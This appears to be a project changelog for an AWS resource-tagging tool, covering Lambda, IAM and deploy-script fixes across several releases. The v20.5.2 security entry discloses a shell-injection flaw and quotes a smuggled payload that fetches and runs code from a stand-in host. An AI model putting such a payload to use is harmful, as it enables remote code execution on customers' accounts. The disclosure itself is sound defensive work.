**Root cause.** AWS CloudTrail's field casing reflects the API's wire format — older services (Kendra, Redshift, Elastic Beanstalk, SageMaker) emit camelCase or lowercase keys (`id`, `clusterIdentifier`, `applicationName`); newer services emit PascalCase (`Id`, `ClusterIdentifier`, `ApplicationName`). The boto3 SDK presents the PascalCase shape to Python code, so handlers written via `resp.get('Id')` silently returned `None` when CloudTrail actually emitted `id`.

**Fix.** New `ci_get(d, key)` helper at the top of the Lambda: case-insensitive dict lookup with exact-match priority (exact casing always wins over a case-folded match to preserve behavior when both variants exist). Only applied to `responseElements` / `requestParameters` reads — not to internal dicts where we control the key shape. Refactored §1.91 (Redshift `clusterIdentifier`), §1.97 (Kendra `Id` → `id`), §1.103 (Elastic Beanstalk `Application.ApplicationName` → nested `application.applicationName`), and proactively simplified SageMaker `CreateDomain` / `CreatePipeline` / `CreateFeatureGroup` hand-coded or-chains (`resp.get('xArn') or resp.get('XArn')`) to use `ci_get`.

**Defense.** 10/10 unit-test matrix for ci_get semantics (exact match wins over case-folded match; both variants work; None handling; non-dict handling; insertion-order tie-break on case-folded collisions).

---

### v20.7.0 — ARN suffix-match fallback (plan-PR #43a, additive subset)

MINOR. Closes §1.31, §1.35, §1.56, §1.57, §1.61, §1.63, §1.65, §1.66, §1.67, §1.68 + roughly 35 other silent-miss classes. No breaking change to existing behavior — the hand-curated `ARN_FIELDS` allowlist remains Tier-1; a new Tier-2 suffix-match runs only when the allowlist misses.

**Root cause.** `extract_arn` reads the subject-resource ARN out of CloudTrail `responseElements`. Every AWS service ships its own field name (`clusterArn`, `functionArn`, `ServiceArn`, `jobQueueArn`, `PhoneNumberArn`, ...). We maintained a hand-curated list of ~90 field names and added to it every time we noticed a silent miss. AWS ships new `*Arn` fields faster than we notice — §1.63 enumerates 46 known-missing fields, and §1.31/§1.35/§1.56/§1.57/§1.65/§1.66/§1.67/§1.68 are the live-confirmed ones. Each miss = tagging path hits `no_arn` skip = customer loses MAP credit with no DLQ entry or alarm.

**What landed.** After the existing allowlist scan runs, a new fallback loop iterates `responseElements` (1-level nested, matching the allowlist's depth) and accepts any key that:

1. ends with `Arn`, `ARN`, or `arn`
2. has a string value starting with `arn:` that parses as a valid 6-segment ARN
3. has an ARN service segment matching the event source (or a declared alias — e.g. `bedrock` events may emit `bedrock-agent` ARNs, `kinesis` events may emit `firehose` ARNs)

**Guards against false positives.** The service-match gate is important: a `CreateFunction` response has both `functionArn` (subject) and `roleArn` (related). The allowlist catches `functionArn` first via its priority list. If a response contained only `someOtherArn: "arn:aws:iam::..."` with a Lambda event source, the fallback would reject it (service mismatch) rather than wrongly tag the IAM role.

**What's NOT in this PR.** The plan's full #43 also deletes ~35 explicit handlers that exist only to bypass the allowlist and removes the `ARN_FIELDS` list entirely. That's held for a follow-up once suffix-match has soaked — deletion is irreversible and the existing 85-service vendor E2E suite is insufficient for the full 98-service sweep the plan requires.

**Verified:** 9/9 unit-test matrix including false-positive rejection (multi-ARN Lambda response picks functionArn not roleArn; non-Arn-suffix keys rejected; plain-ID values rejected; cross-service ARNs rejected). Both Lambda blocks compile; sync-check + cfn-lint + IAM completeness + event-prefix + shell-injection + CFN correctness all green.

---

### v20.6.5 — SSM parameter Intelligent-Tiering (plan-PR #50)

PATCH. Closes audit item §1.60.

**§1.60 — SSM Standard-tier 4KB wall silently fails at ~240 accounts.** `MapConfig` (the JSON configuration that the Lambda reads on every invocation) had no explicit `Tier` on its `AWS::SSM::Parameter` resource, so CFN defaulted it to Standard (4KB Value limit). A customer with ~240+ accounts listed in `scoped_account_ids` generates a Value > 4KB; stack create failed with `ParameterMaxSizeExceeded` and no actionable CFN error message. Added `Tier: Intelligent-Tiering` to both YAML (`map2-auto-tagger-optimized.yaml`) and the configurator's inline template. Intelligent-Tiering stays in the free Standard tier until the Value actually crosses 4KB, at which point AWS auto-upgrades to Advanced ($0.05/parameter/month, $0.60/year for that one parameter). Zero cost impact for normal-sized deployments; graceful auto-upgrade at the 4KB boundary.

No new IAM required — the Intelligent-Tiering upgrade is driven by CloudFormation's deploy-time role at stack create, not by the Lambda. The Lambda's runtime `ssm:GetParameter` grant (scoped to `/auto-map-tagger/${MpeId}/config`) covers both tiers.

---

### v20.6.4 — IAM completeness + CI gate (plan-PR #42)

Tooling + IAM PATCH. YAML runtime Lambda is byte-identical to v20.6.3 except the version stamps and one added IAM row. Closes audit item §1.99; partially addresses §1.64 (introduces the methodology to prevent future siblings).

**§1.99 — Keyspaces `cassandra:Alter` missing.** v20.3.0 (PR #25) shipped the Keyspaces Tier 1 MAP handler with IAM grant `cassandra:TagResource` only. Per the AWS IAM Service Authorization Reference, `keyspaces:TagResource` requires **both** `cassandra:TagResource` and `cassandra:Alter`. Every Keyspaces tagging attempt AccessDenied'd silently — a Tier 1 MAP service claim was live-broken since v20.3.0. Added `cassandra:Alter` to the YAML `ServiceSpecificTagging` policy and to the configurator's inline `TAGGING_PERMISSIONS` mirror. Also added to `.github/sync/tagging-permissions.txt` canonical list.

**New Layer 1 CI check: IAM Completeness (native-dispatch).** `.github/scripts/generate_iam.py` parses `boto3.client('<svc>')` and `get_service_client('<svc>')` calls from the YAML Lambda source, looks up each discovered service's required IAM actions in a hand-curated map (sourced from AWS's IAM Service Authorization Reference), and fails the build if the canonical tagging-permissions list is missing any. The next time someone adds a native-dispatch branch to `do_tag` without the matching IAM grant, CI will block the merge. Prevents future §1.99-class regressions.

**Not addressed in this PR:** the plan's 28-action list (`codeartifact:TagResource`, `appflow:TagResource`, `batch:TagResource`, ...) was audited against the current handler code — only 3 of 28 have any corresponding code (cassandra, cloudformation, geo/location). The other 25 are cargo-cult grants per the plan's own "⚠️ Verify before coding" note ("only add IAM for services we have a handler OR where RGTA dispatches"). RGTA-dispatched services route through `tag:TagResources` + the per-service `<svc>:TagResource` grants already in the canonical list; no additional IAM is required. `cloudformation:DescribeStackSet` (§1.100) was verified as cargo-cult — no handler calls `describe_stack_set`.

---

### v20.6.3 — Configurator-generated shell-script correctness (plan-PR #41)

Tooling-only PATCH. YAML runtime is byte-identical to v20.6.2 except the four version stamps. Closes audit items docx #2, #3, #5, #7.

**docx #2 — `$REGIONS` undefined in multi-account deploy.sh.** The multi-account generator's header set `REGION="…"` (singular) but the stack-state preflight later iterated over `$REGIONS` (plural), which was never defined. The `for CHECK_REGION in $REGIONS` loop silently ran zero iterations, skipping the preflight entirely — a customer running `deploy.sh` on top of a stale `*_IN_PROGRESS` or `ROLLBACK_COMPLETE` stack got no warning. Added `REGIONS="$REGION"` in the multi-account header (multi-account is always pinned to the management-account region selected in the configurator; the plural name is kept to align with the single-account idiom).

**docx #3 — `DEPLOY_STATUS` dead-code guard in multi-account deploy.sh.** The StackSet-instance wait block was gated on `if [ -z "$DEPLOY_STATUS" ]`, but `DEPLOY_STATUS` is initialized to `"NOT STARTED"` at the top of the script. The `-z` test was always false, so the entire 1200-second per-account rollout poll was unreachable. On success, `DEPLOY_STATUS` stayed at `"NOT STARTED"`, which in turn made the backfill-wait block (gated on `[ "$DEPLOY_STATUS" = "SUCCESS" ]`) also never run. Changed the outer guard to `= "NOT STARTED"` and the fallback at block-end likewise, so the block fires on the healthy-path. A 1200s timeout without explicit SUCCESS or FAILURE is treated as SUCCESS (stack create completed; StackSet instance rollout continues asynchronously under CloudFormation's control).

**docx #5 — `printf "$PREFLIGHT_LOG"` treats the log as a format string.** All four report sites replaced with `printf '%b' "$PREFLIGHT_LOG"`. `%b` preserves `\n` → real-newline interpretation (needed — the log is built with literal `\n` escape sequences inside shell-string assignments) while preventing `%` characters in AWS API output from being interpreted as format specifiers.

**docx #7 — Backfill wait polled a nonexistent EventBridge rule.** Both single-account and multi-account backfill-wait loops gated the CloudWatch Logs poll on `aws events describe-rule --name map-auto-tagger-backfill-$MPE` returning `DISABLED`. No such EventBridge rule exists — backfill is implemented as a `Custom::Backfill` CustomResource (one-shot during stack create). Every deploy with backfill enabled silently hit the 1200s timeout before any log poll ran; the customer saw "Backfill is still running" for 20 minutes even when backfill completed in seconds. Removed the rule-state gate; poll the backfill Lambda's log group directly.

**Follow-up identified** (out of scope for this PR, filed for Sprint 2 or later): `generateOrgTemplate` at configurator.html:7099 references `scopedAccountIdsJson` without defining it in its local scope (defined only in `generateMainTemplate` at :5634). A direct `generateOrgTemplate(config)` call throws `ReferenceError`. E2E tests use `deploy_stackset.py` directly, not the configurator-generated deploy.sh, so this never fires in CI — but the `Test deploy.sh generation and execution` job is known-broken in multi-account mode per the Sprint 4 report.

---

### Docs pass — D1–D6 corrections (plan-PR #40, 2026-04-25)

No template version bump — documentation-only corrections against v20.6.2. Closes audit items D1–D6 from the remediation plan's docx series.

- **D1 — Resource-type count aligned to actual.** README, OVERVIEW.md, and COVERAGE.md previously said `140` / `140+` resource types. Actual Lambda handler count is 154 (audit_handler_coverage.py). Updated all five sites to `150+`.
- **D2 — SNS topic name corrected.** INSTRUCTIONS.md step "SNS → Topics → `map-auto-tagger-alerts-…`" was missing the `auto-` prefix; actual topic name is `auto-map-tagger-alerts-${MpeId}` (template line 2074). Customers following the manual-subscribe steps landed on a nonexistent topic.
- **D3 — `tag_non_vpc_services` removed from runtime SSM example.** The INSTRUCTIONS.md SSM `put-parameter` example included `"tag_non_vpc_services": true`, implying customers could tune this at runtime. It is a configurator-only UI control that shapes the generated `scoped_vpc_ids` at deploy time; the runtime Lambda never reads it. Removed from the example and added an explicit field-by-field description of which keys `is_in_scope` actually reads.
- **D4 — Multi-account delete instructions include `delete-stack-instances`.** Prior INSTRUCTIONS.md told customers to run `delete-stack-set` directly, which fails with `StackSetNotEmpty` whenever stack instances exist. Replaced with the correct sequence (delete-stack-instances → wait for SUCCEEDED → delete-stack-set) including `OperationPreferences` for parallel rollout. Also pointed customers at the new v20.6.0 `delete.sh` generator as the recommended path.
- **D5 — COVERAGE.md adds Directory Service, CloudHSM v2, Keyspaces.** PR #25 shipped handlers for Simple AD + Microsoft AD (`ds:AddTagsToResource`), CloudHSM v2 clusters and HSMs (`cloudhsm:TagResource`), and Keyspaces namespaces (`keyspaces:TagResource`), but COVERAGE.md's "Supported Services" table never got updated. Added one row each under Security & Identity / Database.
- **D6 — IAM-without-handler audit verified current.** Spot-checked the COVERAGE.md "Supported Services" table against the Lambda handler list; no ghost claims were found that don't have a corresponding handler or RGTA catch-all. (The deeper handler-gap sweep is tracked separately as plan-PR #53.)

---

### v20.6.2 — Backfill robustness (plan-PR #38)

Tooling-only PATCH; YAML runtime is byte-identical to v20.6.1 except the four version stamps. Closes audit items §1.52 and §1.53. §1.54 verified not applicable — the configurator-generated `BackfillTrigger.ScopedAccounts` is a JSON-encoded Custom Resource property, not a CFN `Type: String` parameter; `json.loads` in the handler correctly parses it (no CSV collapse possible).

**§1.52 — Backfill `lookup_events` retry misses `ThrottledException` variant.** CloudTrail normally throws `ThrottlingException` (with "ing") but the "ed" variant has been observed in this class (same as PR #17). Prior check was `'ThrottlingException' in err_str or 'Rate exceeded' in err_str`; now additionally matches `ThrottledException` for defensive symmetry.

**§1.53 — Backfill always reported SUCCESS with misleading Reason, masking partial failures.** `lookup_events` swallowed CloudTrail errors after 4-retry exhaustion, counted only successful returns, and the Custom Resource response said `Backfill: N sent, 0 errors` even when half the event types failed lookup. Fix: `lookup_events` now returns `(results, lookup_error)` tuple; handler counts how many of the ~140 event types failed lookup; Reason now reports `Backfill: {sent} sent, {send_errors} send errors, {lookup_errors}/{N} event types failed lookup` so operators reading CFN event history can see real outcome. Still reports SUCCESS to CFN (backfill is best-effort — live tagging is unaffected, and a FAILURE here would block stack create for transient CloudTrail throttles). Top-level catch-all Reason also truncates error message to 300 chars to stay under CFN's 4KB Reason cap.

---

### v20.6.1 — Editor update.sh + upgrade.sh SemVer guard hardening (plan-PR #37)

Tooling-only PATCH. YAML runtime is byte-identical to v20.6.0 except for the four version stamps. Closes audit items §1.41, §1.47, §1.48.

**§1.47 — Editor update.sh: missing `--region` on every aws CLI call.** The generated Day-2 account-scope script relied on `AWS_DEFAULT_REGION` / CLI config to target the right region. Customers in CloudShell without that set, or with a different home region than the deployment, either failed the `describe-stack-set` lookup or worse — applied the update to the wrong region's StackSet. Every `aws` call now passes `--region "$REGION"` explicitly.

**§1.48 — Editor update.sh: depends on deprecated S3 staging object.** The script downloaded `s3://auto-map-tagger-<account>/map-auto-tagger-accounts-<mpe>.yaml`, modified scope in place, and re-uploaded. That object is written only by the initial multi-account deploy path and could be garbage-collected, stale, or missing entirely (single-account deploys never wrote it; a deployment later promoted to multi-account wouldn't have it either). Replaced with `describe-stack-set --query StackSet.TemplateBody --output text`. The update also drops the re-upload to S3 — the template lives inside the StackSet.

**§1.41 — Upgrade-mode `compare_versions` misclassified malformed SemVer.** Shell integer tests (`-lt` / `-eq`) on non-numeric operands printed an error to stderr but did not abort the function, so the fall-through `echo "patch"` returned for any unparseable input. Examples that misclassified: `v21.0.0-rc1` → `v20.3.0` returned `patch` (should be error), `v20.6` → `v20.6.0` returned `patch` (should be error). New `is_valid_semver` helper enforces `^v?[0-9]+\.[0-9]+\.[0-9]+$`; `compare_versions` returns `"error"` on unparseable input. `upgrade_one` caller fails closed unless `--force` is passed.

**Not changed:** Editor update.sh's sed-based scope edit (stays readable; downstream would want a structured edit but not in this PR), upgrade.sh's parameter-preservation behavior (already correct as of v20.5.3).

---

### v20.6.0 — Configurator delete.sh flow (PR #48b)

**New feature.** MINOR bump per SemVer — safe in-place upgrade for existing deployments (the YAML runtime is byte-identical to v20.5.4 except for the four version stamps; this PR adds a new configurator UI mode and a new generated script).

**Why:** there was no first-class way to remove a MAP Auto-Tagger deployment. Customers either hand-wrote `delete-stack` / `delete-stack-set` invocations or deleted via the CloudFormation console without consistent coverage of the staging S3 bucket and log groups. Missing in particular: deciding whether the bucket should stay (other deployments may still need it) versus go.

**What you get:** a fourth mode card in `configurator.html` — "Delete existing deployment". Three-step flow (Configure → Review → Download) mirroring Deploy / Editor / Upgrade. Generates `delete-all.sh` (or `delete-<mpe1>-<mpe2>.sh` when scoped to specific MPEs). The script:

- Enumerates matching CloudFormation deployments in the selected region (`map-auto-tagger-mig*`, both single-account Stacks and multi-account StackSets).
- Deletes StackSet instances in parallel (100% tolerance, region parallel), waits ≤30min, then deletes the StackSet itself. For single-account Stacks, runs `delete-stack` and waits for completion.
- Inspects the S3 staging bucket `auto-map-tagger-${ACCOUNT}`: **deleted only if no other MAP Auto-Tagger deployments remain**. Otherwise retained so sibling deployments don't break. Race caveat: two simultaneous scoped delete runs could each see the other's stack and both keep the bucket. Accepted — same class as the TOCTOU window we documented in §1.108.
- Optional opt-in: also delete CloudWatch Log Groups matching `/aws/lambda/map-auto-tagger*`. Off by default because logs are audit history.
- **Never deletes:** `map-migrated` tags on AWS resources (MAP credits remain intact), or StackSet admin/execution IAM roles (shared org scaffolding).

Confirmation: customer types `DELETE` (uppercase) before generation — works for both "delete all" and "delete one MPE" paths (mirrors `delete-stack-set` CLI ergonomics).

Idempotent: missing resources are reported as skipped, not failures. Exit code is non-zero only if at least one targeted resource failed to delete.

**Legacy pre-namespacing detection:** if no `map-auto-tagger-mig*` matches but an unnamespaced `map-auto-tagger` stack (pre-v19) exists in the region, the script prints a clear "delete manually with these commands" message instead of silently exiting. Same pattern as v20.5.4's upgrade.sh.

**MPE ID regex in the UI:** permissive — matches the Lambda runtime's `^mig[a-zA-Z0-9]+$` pattern (alphanumeric of any length after the `mig` prefix). Will tighten to `^mig[a-z0-9]{10}$` (H6 follow-up) once the YAML-side regex decision lands across the repo.

**Limits, accepted:** no pre-delete scope-overlap preflight (the deploy-side scope-intersection preflight from PR #38 protects the other direction). No dry-run mode — idempotency + the typed confirmation are the dry-run equivalent.

**Compat:** v20.6.0 customers running the configurator Delete mode do not need to upgrade the YAML template first. The delete flow targets whatever `map-auto-tagger-mig*` happens to be deployed, regardless of version. Customers on v20.5.4 and earlier can safely use a v20.6.0-generated `delete.sh` against their older deployments.

English-only for the new i18n keys (`ui_mode_delete_title`, `ui_delete_*`, `err_delete_*`); 7 non-English locales fall back to English via existing `t()` behavior. Translation follow-up flagged.

No Layer 2 E2E in this PR — the E2E harness for delete.sh ships as PR #48c per Sprint 7 P3 mandate.

Co-authored-by: Jin Shan Ng (Wave-0 scope, aws-samples PR #27 commits `b034c93` + `a392cea`).

### v20.5.4 — Rename Upgrade-mode output `update.sh` → `upgrade.sh` (PR #48a)

Tooling-only; YAML byte-identical to v20.5.3 except for the four version stamps. No runtime Lambda change. Customers who have already deployed are not affected. Customers running `upgrade.sh` next should re-download from the configurator.

**The collision:** the configurator's Upgrade-mode flow (which replaces Lambda code / IAM / EventBridge to the latest template version) and its Editor-mode flow (which adds or removes accounts from scope without redeploying) both generated a file named `update.sh`. A customer running both flows would get two downloads with the same filename and no way to distinguish "upgrade version" from "change account scope" by name. Renames the Upgrade-mode output to `upgrade.sh`; Editor-mode continues to emit `update.sh`.

Renames are cosmetic — the script body is unchanged, SSM paths are unchanged, CFN resource names are unchanged. A customer with an `update.sh` on disk from v20.5.3 can still run it; it will work identically to v20.5.4's `upgrade.sh`.

Co-authored-by: Jin Shan Ng (aws-samples PR #27 proposal).

### v20.5.3 — Generated update.sh — fix `--use-previous-parameters` (PR #47)

**Severity: high** (every customer upgrade attempt failed on first run). No runtime Lambda change; YAML is byte-identical to v20.5.2 except for the four version stamps.

**The bug (U1):** `configurator.html`'s upgrade-flow generator produced an `update.sh` that called `aws cloudformation update-stack` and `update-stack-set` with `--use-previous-parameters`. That flag does not exist on either command in AWS CLI v2 (only `--use-previous-template`, which is a different thing). Both call sites failed with `Unknown options: --use-previous-parameters`. PR #26 shipped this broken; any customer who downloaded update.sh and tried to upgrade hit the error immediately.

**The fix:** the generated script now calls `describe-stack-set` / `describe-stacks` first to enumerate the current parameter keys, then builds a `--parameters ParameterKey=<K>,UsePreviousValue=true ...` list dynamically. Each existing parameter value is carried forward. Newly-added template parameters (for example `ReconciliationInterval` from v20.5.0) pick up the new template's `Default` automatically because they are omitted from the `--parameters` list — this is the CFN-documented behavior. If the describe call returns an empty result, the script aborts with a clear error rather than proceeding with an empty parameter list.

Affects only the `update.sh` generator; deploy.sh and the in-place scope-edit editor flow are unchanged.

### v20.5.2 — Security: generator-side shell-injection fix (PR #46)

**Security class: supply-chain RCE.** Severity: high. No runtime Lambda change; the YAML template is byte-identical to v20.5.1. Customers who already deployed are NOT affected. Customers generating a fresh `deploy.sh` should re-download from the configurator before next deploy.

**The bug (U4):** `configurator.html` emitted the customer-name field into the generated `deploy.sh` as `CUSTOMER="${customerDisplay}"`, inside double quotes. The JS-side escape only neutralized single quotes. In double-quoted bash, `$(...)`, backticks, `\`, and `$VAR` all still expand. A partner-supplied customer name like `Acme $(curl evil|sh) Corp` would execute the subshell when the customer pasted the generated script into CloudShell — arbitrary code at AdministratorAccess on the customer's management account.

**The fix:** customer-name now emits as `CUSTOMER=${customerDisplay}` (no surrounding quotes) where `customerDisplay` is the output of a `shellSingleQuote` helper that wraps the value in single quotes and escapes embedded single quotes via the canonical `'\''` close-insert-reopen pattern. CR/LF are stripped so a newline cannot escape a shell comment either. Applies to both the single-account and multi-account deploy.sh generators.

**Guardrail:** new Layer 1 CI check `Shell Injection Guard` (`lint_shell_injection.py`) fails the build if the double-quoted customer-value shape is reintroduced. Verified against the regression — reintroducing `CUSTOMER="${customerDisplay}"` fails the check on both emit sites.

### v20.5.1 — Hygiene fixes (SSM TTL, events:TagResource, ConfigParameter output)

Three independent correctness fixes (PR #44). No new capability — tightens existing code against latent failure classes.

**Fixes:**

- **Config SSM cache now has a 60-second TTL.** Previously `_config` was populated on first cold-start call and never invalidated. Warm containers live ~15 min, so an MPE rotation via SSM would be silently misattributed to the old MPE for up to one container lifetime. 60 s bounds the window without meaningful extra SSM load.
- **Added `events:TagResource` IAM permission.** `ServiceSpecificTagging` previously listed only `iotevents:TagResource` (IoT Events, a different service). Tagging a newly-created EventBridge rule / bus / schedule / connection AccessDenied, silently landing in the permanent-actionable DLQ path. Applies to both YAML + configurator-generated templates.
- **CFN Output `ConfigParameter` now returns the real parameter path.** Previously emitted the literal string `/auto-map-tagger/config` instead of `/auto-map-tagger/<mpe>/config`. Customers following docs to `aws ssm get-parameter --name <output>` got `ParameterNotFound`. Fix uses `!Ref MapConfig` so the output stays in sync if the parameter is ever renamed.

All three were previously tracked in memory as H2 / H4 / H5 from the 2026-04-24 correctness sweep. H1 shipped in PR #35, H3 was closed by PR #37's three-path classifier.

### v20.5.0 — Reconciliation Lambda (daily safety-net)

Adds a second Lambda that runs once per day (configurable via new `ReconciliationInterval` CFN parameter) as a safety-net for silent-failure classes the live tagging Lambda cannot catch. Design locked in PR #36.

**What reconciliation does:**

- Enumerates every taggable resource in-account via `resourcegroupstaggingapi:GetResources` (no 90-day CloudTrail limit).
- For each resource: checks the current `map-migrated` tag value.
- **Missing tag** → synthesizes a CloudTrail-shaped event, sends to existing `EventQueue` SQS → live Lambda tags via its normal three-path classifier.
- **Wrong-MPE value** → same path (always overwrite to our MPE). Architecturally safe because PR #38's Q3 Option D preflight prevents overlapping-scope deploys.
- **Correctly tagged** → no action, counted in metrics.

**What reconciliation does NOT do:**

- Not a replacement for live tagging — live Lambda stays the ~60–90 s fast path; reconciliation is 24h catch-up.
- Not a replacement for `BackfillFunction` — backfill covers the <90-day install window; reconciliation runs alongside for ongoing catch-up. Both ship.
- No cross-account — per-account Lambda (matches StackSet architecture per PR #35).
- No pagination checkpoint / resume state — 15-min Lambda ceiling with `ReconciliationTimeoutCanary` metric at 13 min. Deferred until a >100K-resource customer surfaces (design §9).
- No alert-only mode for wrong-MPE — always overwrites (design §3).

**New CFN resources:** `ReconciliationFunction`, `ReconciliationSchedule`, `ReconciliationRole`, `ReconciliationLogGroup` (RetentionInDays 14 matching #29), `ReconciliationSchedulePermission`.

**New CFN parameter:** `ReconciliationInterval` (default `rate(24 hours)`, min 1 hour).

**New CloudWatch metrics** (namespace `MapAutoTagger`):

- `ReconciliationResourcesScanned` — total resources examined per run
- `ReconciliationMissingTag` — resources without any `map-migrated` tag
- `WrongMpeCorrected` — resources with a different `map-migrated` value (dims: `ExpectedMpe`, `FoundMpe`)
- `ReconciliationTimeoutCanary` — fires at 13 min elapsed (trend detector for >100K-resource accounts)
- `ReconciliationSkippedNoCreationTime` — resources RGTA omits `CreationTime` for
- `ReconciliationConfigInvalid` — malformed SSM config
- `ReconciliationRunAborted` — hard-failed RGTA page (rare)
- `ReconciliationEnqueueFailed` — SQS `SendMessage` failure

**New IAM for reconciliation role** (separate from live Lambda role): `ssm:GetParameter` scoped to `/auto-map-tagger/<mpe>/config`, `tag:GetResources`, `ec2:Describe*` for VPC membership, `sqs:SendMessage` on `EventQueue`, `cloudwatch:PutMetricData` (Condition-scoped to `MapAutoTagger` namespace per PR #37 pattern), `logs:*` on own log group.

**Edge case documented in `docs/design-reconciliation.md` §3:** if a customer deployed before Q3 Option D preflight existed (pre-PR #38) AND has an active overlapping peer tagger in their account, reconciliation's always-overwrite would flap daily against the peer. Pre-Q3 customers should remove or re-scope the peer before enabling reconciliation. New customers (post-Q3) cannot reach this state.

### v20.4.0 — Three-path error classifier + scope-intersection preflight (#37, #38)

**Runtime: three-path error classifier (#37)**

- Replaced the binary transient/permanent error handler with three paths:
  - **TRANSIENT**: re-raise → SQS redelivery (up to 5× × 180s). Unchanged from v20.3.0.
  - **PERMANENT_IGNORABLE**: silent ack + CloudWatch metric. Resources genuinely deleted between create and tag (Terraform rollback, test-infra churn) no longer generate SNS noise. New markers: `NoSuchBucket`, `InvalidInstanceID.NotFound`, `DBInstanceNotFound`, `DBClusterNotFoundFault`, `InvalidVolume.NotFound`.
  - **PERMANENT_ACTIONABLE**: SNS alert + CloudWatch metric + re-raise → `EventDLQ`. Tag-quota exhaustion, IAM drift, unknown-permanent conditions (B.7 class). Customer ops must triage.
- Closes §1.115 (SQS `TagQueue` quota), §1.116 (RGTA tag-quota), §1.117 runtime side, §1.119 (SCP `AccessDenied` runtime drift), §1.120 (noisy alerts for benign resource-deleted).
- New CloudWatch metric `MapAutoTagger/TagFailureByClass` with `ErrorClass` + `MpeId` dimensions — triage class without log-grepping.
- New IAM: `cloudwatch:PutMetricData` scoped via `cloudwatch:namespace` Condition to `MapAutoTagger`.
- Configurator UI: blank Alert Email now surfaces a loud warning with "Deploy anyway" confirmation (7-language i18n). Soft-breaking — customers with alternative alerting (SIEM, cross-account CloudWatch) can proceed. Subscriber can be added later via `scripts/add_subscriber.sh` (shipped in #34) without redeploy.

**Deploy-time: Q3 Option D scope-intersection preflight (#38)**

- Prevents cross-Lambda MPE contamination (§1.108) at deploy time. Every new deploy checks scope overlap against existing `map-auto-tagger-*` stacks in the target account and hard-fails with the specific peer + overlap element if overlap exists.
- Rules: `account/ALL` dominates; same-mode → set intersection on shared account IDs or shared VPC IDs; cross-mode → deploy-account-in-peer-list check.
- Extends PR #23 batched `SimulatePrincipalPolicy` with `cloudformation:ListStacks` + `ssm:GetParameter` so missing IAM fails fast with precise remediation instead of masquerading as a scope conflict.
- Unreadable peer SSM config now hard-fails with specific remediation instead of "treat as full conflict" fallback.
- Out of scope per design: TOCTOU on simultaneous deploys, manual `ssm put-parameter` edits post-deploy, bypass-configurator deploy paths.
- Makes the reconciliation Lambda (planned for v20.5.0) able to safely overwrite wrong-MPE values without risking tag flap against a live peer.

**Design docs (#36)**

- Added `docs/design-reconciliation.md` — locked design for the reconciliation Lambda that will ship as v20.5.0. Captures the "ship alongside BackfillFunction, not instead of" decision, the wrong-MPE always-overwrite semantics, and the post-Q3 architectural guarantees that make overwrite safe.

---

### v20.3.1 — Bug-fix sweep (#29, #30, #33, #34, #35)

Multiple small fixes that did not warrant individual MINOR bumps. Grouped here retroactively for readability; each shipped as its own PR against v20.3.0.

- **#29 Log group retention**: `AutoTaggerLogGroup` now has `DeletionPolicy: Delete` + `UpdateReplacePolicy: Delete` + `RetentionInDays: 14` (previously `90`). Fixes the "redeploy fails with ResourceExistenceCheck because the orphaned log group outlived stack delete" footgun. Closes §1.74.
- **#30 Date pattern**: `AgreementStartDate` CFN `AllowedPattern` tightened from `^\d{4}-\d{2}-\d{2}$` to `^(19|20)\d{2}-(0[1-9]|1[0-2])-(0[1-9]|[12]\d|3[01])$`. Rejects impossible months/days at CFN parameter validation. Lambda `is_after_agreement` + `is_within_agreement` + BackfillFunction now wrap `strptime` in try/except returning `False` on `ValueError` rather than propagating. Closes §1.129, §1.130.
- **#33 Scope fixes (CRITICAL)**: `ScopedAccountIds` and `ScopedVpcIds` CFN `Type: String` → `Type: CommaDelimitedList`. JSON-array rendering fixed to produce true N-element arrays from `"111,222,333"` input. S3 `get_bucket_tagging` bare-except narrowed to `NoSuchTagSet` only — prevents overwriting the customer's existing `TagSet` on throttle / SCP-deny / transient 5xx. `is_in_scope` VPC mode now returns `False` when `vpc_id is None` instead of falling through to account-scope (respects the customer's explicit VPC-scope intent). Closes §1.1/U2, §1.2/U3, §1.3/U5.
- **#34 SNS backfill helper**: new `scripts/add_subscriber.sh <MpeId> <email>` for existing customers who deployed with the SNS topic but no subscriber. INSTRUCTIONS.md monitoring section leads with "Alerts don't fire unless you subscribe." Existing-customer half of §1.117.
- **#35 Cross-account rip-out**: deleted ~62 LOC of unused cross-account boto3 machinery in the Lambda. Cross-account assume was always dead code; the per-account StackSet architecture is the only supported deployment path. Also removes an unbounded-growth cache and a silent `get_service_client` failure mode that caused permanent tag drops on assume-role failure. Resolves H1.

### v20.3.0 — Tier 1 MAP service handlers (#25)

> **⚠️ Retraction note (added 2026-04-26, plan-PR #56 D12):** Two of the three Tier 1 handlers shipped in v20.3.0 were live-broken at release:
> - **Keyspaces** AccessDenied on every `CreateKeyspace` — IAM policy had `cassandra:TagResource` but missed `cassandra:Alter`, which the AWS IAM Service Authorization Reference requires for `keyspaces:TagResource`. Fixed in v20.6.4 (§1.99, PR #54).
> - **Managed Microsoft AD** silently dropped tags during the `Creating` directory status because `"Directory Status: Creating"` was not in `TRANSIENT_MARKERS` → classified as permanent → no SQS redelivery. Fixed in v20.5.1 (§1.98, PR #44).
> - **CloudHSM v2** was never live-tested at release; status "covered but unverified" until a dedicated E2E fixture lands (cluster init is 10–15 minutes, kept out of the Layer 2 budget).
>
> The bullets below describe what was shipped in code at v20.3.0. Customers running v20.3.0–v20.6.3 should upgrade via `upgrade.sh` to get the live-tagging fixes.

- Added auto-tagging for services on the MAP 2.0 Included Services List that previously had no handler — customers in affected verticals were silently losing credits:
  - **Amazon Keyspaces** (Cassandra-compatible): `CreateKeyspace`
  - **AWS Directory Service**: `CreateDirectory` (Simple AD), `CreateMicrosoftAD` (Managed Microsoft AD)
  - **AWS CloudHSM v2**: `CreateCluster`, `CreateHsm` (HSMs tag through the parent cluster ARN)
- Added IAM permissions: `ds:AddTagsToResource`, `cloudhsm:TagResource`. `cassandra:TagResource` was already granted.
- Added service-specific dispatch for these three services (Resource Groups Tagging API coverage for Keyspaces/DS/CloudHSM is inconsistent; calling the native tag APIs is safer). All three services use distinct API shapes — Keyspaces expects lowercase `{key, value}`, DS and CloudHSM take raw resource IDs instead of ARNs.
- AD Connector (`ConnectDirectory`) intentionally deferred — requires expanding the EventBridge prefix list to admit `Connect*` events, which has broader side effects.
- E2E fixtures deferred to a follow-up PR (CloudHSM cluster initialization is 10–15 minutes, AD provisioning similar; keeping Layer 2 runtime bounded).

### Architecture overhaul: EventBridge → SQS → Lambda

- Replaced direct EventBridge → Lambda invocation with SQS queue (14-day message retention vs EventBridge's 24-hour retry limit)
- Added Dead Letter Queue for events that fail after 5 SQS retries (180s visibility timeout each)
- Added CloudWatch alarm on DLQ depth → SNS notification
- Removed `ReservedConcurrentExecutions` — SQS handles throttling naturally
